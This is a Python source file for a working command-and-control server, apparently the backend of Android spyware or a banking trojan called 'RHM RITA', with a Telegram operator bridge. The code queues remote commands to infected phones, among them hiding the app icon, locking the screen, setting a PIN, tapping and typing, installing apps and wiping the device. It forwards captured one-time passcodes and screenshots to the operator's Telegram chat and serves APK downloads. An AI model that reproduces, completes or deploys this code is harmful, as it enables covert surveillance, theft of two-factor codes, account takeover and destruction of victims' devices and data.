#!/usr/bin/env python3
"""RHM RITA C2 endpoint (stdlib only, TLS optional, Telegram operator bridge).

Endpoints:
  GET  /health
  POST /api       -> device heartbeat + telemetry in, command queue out
  POST /api/upload-> screenshot / bulk payload
  POST /queue     -> operator terminal pushes commands to a device (wakes queued work on next poll)
  GET  /events    -> telemetry stream (optional ?since=N)
  GET  /uploads   -> uploaded frames (optional ?since=N); real screenshots are also pushed to Telegram
  GET  /devices   -> last known state per device_id
  GET  /screen    -> latest JPEG frame
  GET  /screen.json
  GET  /downloads/<file>
  POST /tg-webhook-> Telegram bot command bridge

TLS pin to compile into app/build.gradle.kts:
  openssl s_client -connect HOST:443 -servername HOST </dev/null 2>/dev/null \
    | openssl x509 -pubkey -noout | openssl pkey -pubin -outform der \
    | openssl dgst -sha256 -binary | openssl enc -base64
Prefix result with "sha256/".
"""
import base64
import hmac
import json
import os
import ssl
import sys
import threading
import time
import urllib.parse
import urllib.request
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ROOT_DIR = os.path.dirname(BASE_DIR)
STATE_FILE = os.environ.get("RITA_STATE_FILE", os.path.join(BASE_DIR, "state.json"))
CHAT_FILE = os.path.join(ROOT_DIR, "deploy", "telegram_chat.txt")
TUNNEL_URL_FILE = os.path.join(ROOT_DIR, "deploy", "tunnel_url.txt")

TOKEN = os.environ.get("RITA_TOKEN", "change-me")
CERT = os.environ.get("RITA_CERT", "server.crt")
KEY = os.environ.get("RITA_KEY", "server.key")
TG_TOKEN = os.environ.get("RITA_TELEGRAM_TOKEN", "")
TG_CHAT = os.environ.get("RITA_TELEGRAM_CHAT", "")
TG_API = "https://api.telegram.org/bot"

CMD_KEYS = {"kiosk_lock", "kiosk_release", "lock_screen", "set_pin", "clear_pin",
            "camera_off", "camera_on", "hide_icon", "show_icon", "policy_state",
            "home", "back", "recents", "notifications", "quick_settings",
            "power_dialog", "launch_app", "open_url", "kill_app", "list_apps", "app_info",
            "install_app", "uninstall_app", "tap", "swipe", "type_text",
            "click_text", "screen_text", "otp", "screenshot", "self_update",
            "reboot", "wipe"}
NUMERIC_KEYS = {"x", "y", "x1", "y1", "x2", "y2", "duration"}

LOCK = threading.Lock()
LAST_PERSIST = 0.0
COMMANDS = {}
EVENTS = []
UPLOADS = []
DEVICES = {}
ONLINE_SENT = set()
TG_DEVICE = ""


def log(msg):
    print(msg, file=sys.stderr, flush=True)


def _since(q):
    try:
        return max(0, int(q.get("since", ["0"])[0]))
    except Exception:
        return 0


def load_state():
    global COMMANDS, EVENTS, DEVICES, UPLOADS, ONLINE_SENT
    if not os.path.isfile(STATE_FILE):
        return
    try:
        with open(STATE_FILE, encoding="utf-8") as f:
            s = json.load(f)
        COMMANDS = s.get("commands", {})
        EVENTS = s.get("events", [])[-500:]
        DEVICES = s.get("devices", {})
        UPLOADS = s.get("uploads", [])[-40:]
        for item in UPLOADS:
            if isinstance(item, dict):
                item.pop("token", None)
        ONLINE_SENT = set(s.get("online_sent", []))
        log("state_loaded events=%d devices=%d" % (len(EVENTS), len(DEVICES)))
    except Exception as e:
        log("state_load_failed: %s" % e)


def save_state():
    global LAST_PERSIST
    try:
        tmp = STATE_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump({
                "commands": COMMANDS,
                "events": EVENTS[-500:],
                "devices": DEVICES,
                "uploads": UPLOADS[-40:],
                "online_sent": sorted(ONLINE_SENT),
            }, f, separators=(",", ":"), ensure_ascii=False)
        os.replace(tmp, STATE_FILE)
        LAST_PERSIST = time.time()
    except Exception as e:
        log("state_save_failed: %s" % e)


def telegram_chat():
    try:
        if os.path.isfile(CHAT_FILE):
            v = open(CHAT_FILE, encoding="utf-8").read().strip()
            if v:
                return v
    except Exception:
        pass
    return TG_CHAT


def set_telegram_chat(chat):
    try:
        os.makedirs(os.path.dirname(CHAT_FILE), exist_ok=True)
        with open(CHAT_FILE, "w", encoding="utf-8") as f:
            f.write(str(chat))
    except Exception as e:
        log("chat_save_failed: %s" % e)


def tg_api(method, post=False, **params):
    if not TG_TOKEN:
        return {}
    url = TG_API + TG_TOKEN + "/" + method
    data = None
    if post:
        data = urllib.parse.urlencode(params).encode()
    elif params:
        url += "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, data=data, method="POST" if post else "GET")
    with urllib.request.urlopen(req, timeout=12) as resp:
        return json.loads(resp.read().decode())


def tg_send(text, chat=None, parse_mode=None):
    chat = chat or telegram_chat()
    if not TG_TOKEN or not chat:
        return False
    try:
        p = {"chat_id": chat, "text": text[:4000], "disable_web_page_preview": "true"}
        if parse_mode:
            p["parse_mode"] = parse_mode
        tg_api("sendMessage", post=True, **p)
        return True
    except Exception as e:
        log("telegram_notify_failed: %s" % e)
        return False


def tg_send_photo(raw, caption, chat=None):
    chat = chat or telegram_chat()
    if not TG_TOKEN or not chat:
        return False
    boundary = "----RitaBoundary" + uuid.uuid4().hex
    fields = {"chat_id": str(chat), "caption": caption[:1000]}
    parts = []
    for k, v in fields.items():
        parts.append(("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                      % (boundary, k, v)).encode())
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"photo\"; "
                  "filename=\"screen.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n"
                  % boundary).encode())
    parts.append(raw)
    parts.append(("\r\n--%s--\r\n" % boundary).encode())
    body = b"".join(parts)
    req = urllib.request.Request(
        TG_API + TG_TOKEN + "/sendPhoto",
        data=body,
        headers={"Content-Type": "multipart/form-data; boundary=" + boundary},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=20):
            return True
    except Exception as e:
        log("telegram_photo_failed: %s" % e)
        return False


def notify_online(did, payload):
    tier = payload.get("control_tier") or (
        "device_owner" if payload.get("device_owner") else
        "device_admin" if payload.get("device_admin") else
        "accessibility" if payload.get("accessibility") else "unprivileged"
    )
    model = payload.get("model", "unknown")
    sdk = payload.get("sdk", "?")
    msg = ("RHM RITA · DEVICE ONLINE\nid: %s\nmodel: %s (SDK %s)\ntier: %s\nready: %s"
           % (did, model, sdk, tier, str(tier != "unprivileged").lower()))
    log(msg)
    if tg_send(msg):
        log("telegram_notify_ok chat=" + str(telegram_chat()))


def forward_telegram_event(item):
    if not TG_TOKEN or not isinstance(item, dict):
        return
    ev = item.get("event")
    if ev in ("device_online", "app_launched", "otp"):
        data = item.get("data") or {}
        if ev == "otp":
            text = "RHM RITA · OTP\ncode: %s\nsource: %s" % (
                data.get("code", "?"), data.get("source", "?"))
        else:
            text = "RHM RITA · %s\n%s" % (ev.upper(), json.dumps(data, ensure_ascii=False)[:600])
        tg_send(text)
    elif item.get("id"):
        # command result returned by the device
        keep = ("id", "event", "cmd", "ok", "status", "queued", "queued_upload", "released",
                "lock_task", "kiosk", "kiosk_requested", "tier", "device_owner", "device_admin",
                "accessibility", "notifications", "sms", "projection", "code", "width", "height",
                "bytes", "error", "result", "data", "was_locked")
        compact = {k: v for k, v in item.items() if k in keep}
        if isinstance(item.get("text"), str):
            compact["text"] = item["text"][:1500]
        if isinstance(item.get("packages"), list):
            compact["packages_count"] = len(item["packages"])
        tg_send("RITA · RESULT " + json.dumps(compact, ensure_ascii=False)[:3000])


def tg_inline():
    return ("RHM RITA · BOT ONLINE\n"
            "/status · /devices · /events [N]\n"
            "/use <did> · /queue <cmd> [k=v ...]\n"
            "/photo · /id · /help\n"
            "أوامر مباشرة: kiosk_lock · kiosk_release · screenshot · screen_text · otp\n"
            "tap x=.. y=.. · swipe x1=.. y1=.. x2=.. y2=.. · type_text text=.. · click_text labels=A|B\n"
            "launch_app package=.. · kill_app package=.. · list_apps · app_info package=..\n"
            "install_app url=.. · uninstall_app package=.. · self_update · reboot · wipe")


def parse_kv(tokens):
    """Parses k=v pairs; tokens without '=' continue the previous value (supports spaces in text)."""
    args = {}
    cur_key = None
    cur_val = []

    def store(k, v):
        if k is None:
            return
        if k in NUMERIC_KEYS:
            try:
                v = float(v) if "." in v else int(v)
            except ValueError:
                pass
        elif v.lower() in ("true", "false"):
            v = v.lower() == "true"
        args[k] = v

    for t in tokens:
        if "=" in t:
            if cur_key is not None:
                store(cur_key, " ".join(cur_val))
            cur_key, first = t.split("=", 1)
            cur_val = [first]
        elif cur_key is not None:
            cur_val.append(t)
    if cur_key is not None:
        store(cur_key, " ".join(cur_val))
    return args


def selected_device():
    global TG_DEVICE
    if TG_DEVICE and TG_DEVICE in DEVICES:
        return TG_DEVICE
    if len(DEVICES) == 1:
        return next(iter(DEVICES))
    return ""


def handle_tg_update(upd):
    if not isinstance(upd, dict):
        return
    msg = upd.get("message") or upd.get("my_chat_member") or {}
    chat = (msg.get("chat") or {}).get("id")
    if chat is None:
        return
    chat_s = str(chat)
    known = str(telegram_chat() or "")
    if not known:
        set_telegram_chat(chat_s)
        tg_send("RHM RITA LINKED OK\nchat: " + chat_s, chat=chat_s)
        return
    if chat_s != known:
        tg_send("UNAUTHORIZED", chat=chat_s)
        return

    if upd.get("my_chat_member"):
        tg_send("RHM RITA LINKED OK", chat=chat_s)
        return

    text = (msg.get("text") or "").strip()
    if not text:
        return
    parts = text.split()
    cmd = parts[0].split("@")[0].lower().lstrip("/")
    rest = parts[1:]

    if cmd in ("start", "help"):
        tg_send(tg_inline(), chat=chat_s)
        return
    if cmd == "id":
        tg_send("chat_id: " + chat_s + "\ndevice: " + (selected_device() or "(none)"), chat=chat_s)
        return
    if cmd == "status":
        with LOCK:
            st = {
                "tunnel": public_base_url(),
                "devices": len(DEVICES),
                "events": len(EVENTS),
                "queued": sum(len(v) for v in COMMANDS.values()),
                "telegram": "linked",
                "selected": selected_device(),
            }
        tg_send("RHM RITA · STATUS\n" + json.dumps(st, ensure_ascii=False, indent=1), chat=chat_s)
        return
    if cmd == "devices":
        with LOCK:
            snap = dict(DEVICES)
        tg_send("RHM RITA · DEVICES\n" + (json.dumps(snap, ensure_ascii=False, indent=1)[:3500] if snap else "(none)"), chat=chat_s)
        return
    if cmd == "events":
        n = 20
        if rest:
            try:
                n = max(1, min(int(rest[0]), 100))
            except ValueError:
                pass
        with LOCK:
            tail = EVENTS[-n:]
        body = "\n".join(json.dumps(e, ensure_ascii=False)[:400] for e in tail) or "(none)"
        tg_send("RHM RITA · EVENTS (%d)\n" % len(tail) + body[-3800:], chat=chat_s)
        return
    if cmd == "use":
        if not rest:
            tg_send("usage: /use <device_id>", chat=chat_s)
            return
        global TG_DEVICE
        TG_DEVICE = rest[0]
        tg_send("selected: " + TG_DEVICE + (" (known)" if TG_DEVICE in DEVICES else " (not seen yet)"), chat=chat_s)
        return
    if cmd in ("photo", "screen", "screenshot"):
        with LOCK:
            frames = [x for x in UPLOADS if isinstance(x.get("frame"), dict) and x["frame"].get("data")]
        if not frames:
            tg_send("no frames uploaded yet", chat=chat_s)
            return
        f = frames[-1]["frame"]
        try:
            raw = base64.b64decode(f["data"])
            tg_send_photo(raw, "RHM RITA · %sx%s" % (f.get("width", "?"), f.get("height", "?")), chat=chat_s)
        except Exception as e:
            tg_send("frame_decode_error: %s" % e, chat=chat_s)
        return
    if cmd in ("queue", "q", "run", "cmd", "") or cmd in CMD_KEYS:
        if not rest and cmd in ("queue", "q", "run", "cmd"):
            tg_send("usage: /queue <cmd> [k=v ...]", chat=chat_s)
            return
        # "/queue /screenshot" and "/queue screenshot" are both accepted.
        name = cmd if cmd in CMD_KEYS else (rest[0].lstrip("/") if rest else "")
        tokens = rest if cmd in CMD_KEYS else rest[1:]
        if name not in CMD_KEYS:
            tg_send("unknown command: " + name, chat=chat_s)
            return
        did = selected_device()
        if not did:
            tg_send("set device with /use <did>\nknown: " + str(list(DEVICES)), chat=chat_s)
            return
        cid = uuid.uuid4().hex[:10]
        with LOCK:
            COMMANDS.setdefault(did, []).append({"id": cid, "cmd": name, "args": parse_kv(tokens)})
            save_state()
        tg_send("QUEUED %s %s -> %s" % (cid, name, did), chat=chat_s)
        return
    tg_send("unknown command. /help for list.", chat=chat_s)


def public_base_url():
    # Explicit deployment URL always wins. A stale local tunnel file must never
    # override Render (RENDER_EXTERNAL_URL) or a configured RITA_PUBLIC_URL.
    env_url = (os.environ.get("RITA_PUBLIC_URL") or os.environ.get("RENDER_EXTERNAL_URL") or "").strip()
    if env_url:
        return env_url.rstrip("/")
    try:
        if os.path.isfile(TUNNEL_URL_FILE):
            v = open(TUNNEL_URL_FILE, encoding="utf-8").read().strip()
            if v:
                return v.rstrip("/")
    except Exception:
        pass
    return ""


def tg_webhook_sync_enabled():
    # Only the instance that owns the public deployment may touch Telegram's webhook.
    # Render injects RENDER_EXTERNAL_URL; a local/legacy server (even when started
    # with RITA_PUBLIC_URL for links) must stay out of getWebhookInfo/setWebhook,
    # otherwise a flaky local route logs tg_webhook_sync_err every minute or can
    # repoint the bot webhook by mistake. Other hosts opt in with RITA_WEBHOOK_SYNC=1.
    flag = os.environ.get("RITA_WEBHOOK_SYNC")
    if flag == "0":
        return False
    if flag == "1":
        return True
    return bool((os.environ.get("RENDER_EXTERNAL_URL") or "").strip())


def tg_sync_webhook_loop():
    if not TG_TOKEN or not tg_webhook_sync_enabled():
        return
    last_err = None
    while True:
        try:
            url = public_base_url()
            if url:
                # Checked every minute, not only on URL change: if anything else
                # (e.g. a legacy local server) repoints the webhook, self-heal here.
                info = tg_api("getWebhookInfo").get("result", {})
                want = url.rstrip("/") + "/tg-webhook"
                if info.get("url") != want:
                    tg_api("setWebhook", post=True, url=want,
                           allowed_updates=json.dumps(["message", "my_chat_member"]),
                           drop_pending_updates="true")
                    log("tg_webhook_set " + want)
                if last_err is not None:
                    log("tg_webhook_sync_recovered")
                    last_err = None
        except Exception as e:
            msg = str(e)
            if msg != last_err:
                log("tg_webhook_sync_err: %s" % msg)
                last_err = msg
        time.sleep(60)


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def handle_one_request(self):
        try:
            super().handle_one_request()
        except (ConnectionResetError, BrokenPipeError, ConnectionAbortedError, OSError):
            self.close_connection = True

    def send_json(self, code, obj):
        raw = json.dumps(obj, separators=(",", ":")).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "X-Rita-Token,Content-Type")
        self.send_header("Access-Control-Allow-Methods", "GET,POST,OPTIONS")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "X-Rita-Token,Content-Type")
        self.send_header("Access-Control-Allow-Methods", "GET,POST,OPTIONS")
        self.end_headers()

    def read_body(self):
        n = int(self.headers.get("Content-Length", "0") or 0)
        if n < 0 or n > 10 * 1024 * 1024:
            raise ValueError("body_too_large")
        return json.loads(self.rfile.read(n).decode() or "{}")

    def authorized(self, body, query):
        # Fail closed when the deployment token was never configured.
        if not TOKEN or TOKEN == "change-me":
            return False
        tok = body.get("token") or query.get("token", [None])[0] or self.headers.get("X-Rita-Token")
        return bool(tok) and hmac.compare_digest(str(tok), TOKEN)

    def do_GET(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        if u.path == "/health":
            self.send_json(200, {"ok": True})
            return
        if u.path.startswith("/downloads/"):
            name = os.path.basename(u.path)
            fp = os.path.join(BASE_DIR, "downloads", name)
            if os.path.isfile(fp):
                with open(fp, "rb") as fh:
                    raw = fh.read()
                ctype = ("application/json" if name.lower().endswith(".json")
                         else "application/vnd.android.package-archive")
                self.send_response(200)
                self.send_header("Content-Type", ctype)
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Disposition", 'attachment; filename="%s"' % name)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)
            else:
                self.send_json(404, {})
            return
        if not self.authorized({}, q):
            self.send_json(401, {"error": "unauthorized"})
            return
        if u.path == "/screen":
            with LOCK:
                frames = [x for x in UPLOADS if isinstance(x.get("frame"), dict) and x["frame"].get("data")]
            if not frames:
                self.send_response(204)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
                return
            f = frames[-1]["frame"]
            raw = base64.b64decode(f["data"])
            self.send_response(200)
            self.send_header("Content-Type", "image/jpeg")
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
            return
        if u.path == "/screen.json":
            with LOCK:
                n = sum(1 for x in UPLOADS if isinstance(x.get("frame"), dict) and x["frame"].get("data"))
            self.send_json(200, {"frames": n, "ts": int(time.time() * 1000)})
            return
        with LOCK:
            if u.path == "/events":
                since = _since(q)
                self.send_json(200, {"events": EVENTS[since:], "next": len(EVENTS)})
            elif u.path == "/uploads":
                since = _since(q)
                self.send_json(200, {"uploads": UPLOADS[since:], "next": len(UPLOADS)})
            elif u.path == "/devices":
                self.send_json(200, {"devices": DEVICES})
            else:
                self.send_json(404, {})
        return

    def do_POST(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        try:
            body = self.read_body()
        except Exception:
            self.send_json(400, {"error": "bad_json"})
            return

        if u.path == "/tg-webhook":
            try:
                threading.Thread(target=handle_tg_update, args=(body,), daemon=True).start()
                log("tg_webhook_captured chat=" + str(((body.get("message") or body.get("my_chat_member") or {}).get("chat") or {}).get("id")))
            except Exception as e:
                log("tg_webhook_err: %s" % e)
            self.send_json(200, {"ok": True})
            return

        if not self.authorized(body, q):
            self.send_json(401, {"error": "unauthorized"})
            return

        did = body.get("device_id", "unknown")
        notify = []
        upload_photo = None
        with LOCK:
            if u.path == "/queue":
                cmds = body.get("commands", [])
                if not isinstance(cmds, list):
                    self.send_json(400, {"error": "commands_must_be_list"})
                    return
                COMMANDS.setdefault(did, []).extend(cmds)
                save_state()
                self.send_json(200, {"queued": len(cmds), "device": did})
                return

            if u.path == "/api/upload":
                entry = dict(body) if isinstance(body, dict) else {"value": body}
                entry.pop("token", None)  # never persist the shared secret inside upload records
                UPLOADS.append(entry)
                UPLOADS[:] = UPLOADS[-40:]
                save_state()
                self.send_json(200, {"stored": True, "index": len(UPLOADS)})
                frame = entry.get("frame")
                if entry.get("kind") == "screenshot" and entry.get("device_id") and isinstance(frame, dict) and frame.get("data"):
                    upload_photo = (frame, str(entry.get("device_id")))
            elif u.path == "/api":
                evs = body.get("events", [])
                if not isinstance(evs, list):
                    evs = []
                EVENTS.extend(evs)
                EVENTS[:] = EVENTS[-500:]
                if body.get("state"):
                    DEVICES[did] = body["state"]
                if did not in ONLINE_SENT:
                    for e in evs:
                        if isinstance(e, dict) and e.get("event") in ("app_launched", "device_online"):
                            ONLINE_SENT.add(did)
                            notify.append(("online", did, e.get("data") or body.get("state") or {}))
                            break
                notify.extend(("event", None, e) for e in evs)
                queue = COMMANDS.get(did, [])
                COMMANDS[did] = []
                # Persist every queue/event change; idle heartbeats only refresh the device row every 5s.
                if evs or queue or (time.time() - LAST_PERSIST) >= 5.0:
                    save_state()
                self.send_json(200, {"commands": queue})
            else:
                self.send_json(404, {})
                return

        if upload_photo:
            frame, did_up = upload_photo
            try:
                raw = base64.b64decode(frame["data"])
                caption = "RHM RITA · SCREENSHOT\n%sx%s · %.1f KB · %s" % (
                    frame.get("width", "?"), frame.get("height", "?"), len(raw) / 1024.0, did_up[:16])
                if tg_send_photo(raw, caption):
                    log("telegram_screenshot_sent %d bytes" % len(raw))
            except Exception as e:
                log("screenshot_forward_failed: %s" % e)
        for kind, key, payload in notify:
            if kind == "online":
                notify_online(key, payload)
            else:
                forward_telegram_event(payload)
        return


def main():
    load_state()
    port = int(os.environ.get("RITA_PORT") or os.environ.get("PORT") or "443")
    srv = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    no_tls = os.environ.get("RITA_NO_TLS") == "1" or not (os.path.exists(CERT) and os.path.exists(KEY))
    if not no_tls:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(CERT, KEY)
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    if TG_TOKEN:
        threading.Thread(target=tg_sync_webhook_loop, daemon=True).start()
    log("RHM RITA endpoint listening on %d (tls=%s tg=%s)" % (port, not no_tls, bool(TG_TOKEN)))
    srv.serve_forever()


if __name__ == "__main__":
    main()
